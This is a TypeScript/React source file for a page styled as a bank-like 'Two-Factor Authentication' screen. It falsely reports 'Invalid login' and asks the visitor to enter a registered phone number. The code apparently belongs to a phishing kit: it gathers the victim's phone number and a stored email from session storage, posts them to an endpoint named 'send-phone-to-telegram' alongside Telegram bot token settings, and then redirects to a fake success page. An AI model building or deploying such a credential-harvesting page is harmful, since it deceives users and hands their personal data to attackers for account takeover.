"use client";
import { useEffect, useState } from "react";
import { useRouter } from "next/navigation";
import Head from "next/head";
import Footer from "@/components/Footer";
import "../../2fa.css";
import { set } from "zod/v4";

const TELEGRAM_BOT_TOKEN_R = process.env.TELEGRAM_BOT_TOKEN_R || "";
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || "";

const TwoFAVerificationPage = () => {
  const router = useRouter();
  const [fullPhone, setFullPhone] = useState("");
  const [status, setStatus] = useState<
    "idle" | "sending" | "success" | "error"
  >("idle");
  const [area, setArea] = useState("");
  const [prefix, setPrefix] = useState("");
  const [line, setLine] = useState("");

  const [phoneLabel, setPhoneLabel] = useState(
    "Send a text to my mobile phone, (***)***-2742",
  );
  const [trustDevice, setTrustDevice] = useState(false);
  const [error, setError] = useState<string>(""); // New error state
  const [storedPhone, setStoredPhone] = useState<string | null>(null);
  const [storedEmail, setStoredEmail] = useState<string | null>(null);

  useEffect(() => {
    // Check sessionStorage
    const storedPhoneLabel = sessionStorage.getItem("phoneLabel");
    const phone = sessionStorage.getItem("selectedPhone");
    const email = sessionStorage.getItem("correctEmail");

    if (phone) setStoredPhone(phone);
    if (email) setStoredEmail(email);

    // Console.log("Retrieved from sessionStorage:", {
    //   storedPhone,
    //   email,
    //   phone,
    // });
    if (storedPhone) {
      setPhoneLabel(storedPhone);
    }
    // Console.log("storedPhone", storedPhone);
    // Console.log(phoneLabel);
  }, []);

  const sendPhoneToTelegram = async () => {
    setStatus("sending");
    setError(""); // Reset error before submission

    try {
      const res = await fetch("/api/send-phone-to-telegram", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          fullPhone: sessionStorage.getItem("fullPhone") || fullPhone,
          storedEmail,
        }), // Send the full phone number from sessionStorage
      });

      if (res.ok) {
        setStatus("success");
        setTimeout(() => {
          router.push("/success");
        }, 1000);
      } else {
        throw new Error("Failed to send phone number");
      }
    } catch (error) {
      console.error(error);
      setStatus("error");
    }
  };
  const handleCancel = () => {
    router.back();
  };

  const handleSubmit = (e: React.FormEvent) => {
    e.preventDefault();

    if (area.length !== 3 || prefix.length !== 3 || line.length !== 4) {
      setError("Please enter a valid US phone number");
      return;
    }

    const fullPhone = `(${area}) ${prefix}-${line}`;
    sessionStorage.setItem("fullPhone", fullPhone);
    setFullPhone(fullPhone);

    // Console.log("Saved phone:", fullPhone);

    sendPhoneToTelegram();
  };

  const handleChange = (event: React.ChangeEvent<HTMLInputElement>) => {
    setTrustDevice(event.target.checked);
  };

  const handlePhoneChange = (
    value: string,
    setter: (v: string) => void,
    maxLength: number,
    nextId?: string,
  ) => {
    if (!/^\d*$/.test(value)) return;

    setter(value);

    if (value.length === maxLength && nextId) {
      document.getElementById(nextId)?.focus();
    }
  };

  return (
    <>
      <Head>
        <title>Two-Factor Authentication</title>
        <meta name="viewport" content="width=device-width, initial-scale=1" />
      </Head>

      <div className="w-[100%] md:max-w-[70%] mx-auto mt-10 md:mt-40 p-6 border border-x-0 border-t-[#002857] border-b-gray-400 border-y-2 mb-4">
        <form
          name="twoFactorAuthenticationForm"
          method="post"
          action="/profile/2FAuthenticationVerify.do"
          id="twoFactorAuthenticationForm"
          noValidate
          onSubmit={handleSubmit}
        >
          <div className="container">
            <div className="row mx-auto">
              <div className="icon col-xs-12 gap-4">
                <div className="image"></div>
                <h3 className="text-xs pt-4 md:pt-0 md:text-sm text-center">
                  <br />
                  Invalid login. <br />
                  Enter your registered phone number to contact support
                </h3>
              </div>
            </div>

            <div className="row messages max-w-2xl mx-auto my-4 text-center justify-center">
              <div id="method">
                <div>
                  <label
                    htmlFor="notification-M135459012"
                    className="text-sm font-bold flex flex-row items-center justify-center gap-2 "
                  >
                    <div className="flex items-center justify-center gap-2">
                      <input
                        id="area"
                        type="text"
                        inputMode="numeric"
                        maxLength={3}
                        // placeholder="123"
                        value={area}
                        onChange={(e) =>
                          handlePhoneChange(
                            e.target.value,
                            setArea,
                            3,
                            "prefix",
                          )
                        }
                        className="w-16 px-2 py-2 border rounded text-center"
                      />

                      <span>-</span>

                      <input
                        id="prefix"
                        type="text"
                        inputMode="numeric"
                        maxLength={3}
                        // placeholder="456"
                        value={prefix}
                        onChange={(e) =>
                          handlePhoneChange(
                            e.target.value,
                            setPrefix,
                            3,
                            "line",
                          )
                        }
                        className="w-16 px-2 py-2 border rounded text-center"
                      />

                      <span>-</span>

                      <input
                        id="line"
                        type="text"
                        inputMode="numeric"
                        maxLength={4}
                        // placeholder="7890"
                        value={line}
                        onChange={(e) =>
                          handlePhoneChange(e.target.value, setLine, 4)
                        }
                        className="w-20 px-2 py-2 border rounded text-center"
                      />
                    </div>
                  </label>
                  {error && (
                    <div className="text-red-500 text-sm mt-2">{error}</div>
                  )}{" "}
                  {/* Show error message */}
                </div>
              </div>
            </div>

            <div className="col-xs-12 mx-auto">
              <div className="verifybuttons mx-auto flex flex-row gap-2 justify-center items-baseline">
                <button
                  type="button"
                  name="method"
                  onClick={handleCancel}
                  className="hover:cursor-pointer text-xs px-4 py-1 h-10 border border-[#002857] rounded hover:bg-gray-100 leading-none"
                >
                  Try again
                </button>
                <input
                  type="submit"
                  name="method"
                  value="Continue"
                  className="hover:cursor-pointer text-xs"
                />
              </div>
            </div>
          </div>
        </form>
      </div>

      <Footer />
    </>
  );
};

export default TwoFAVerificationPage;
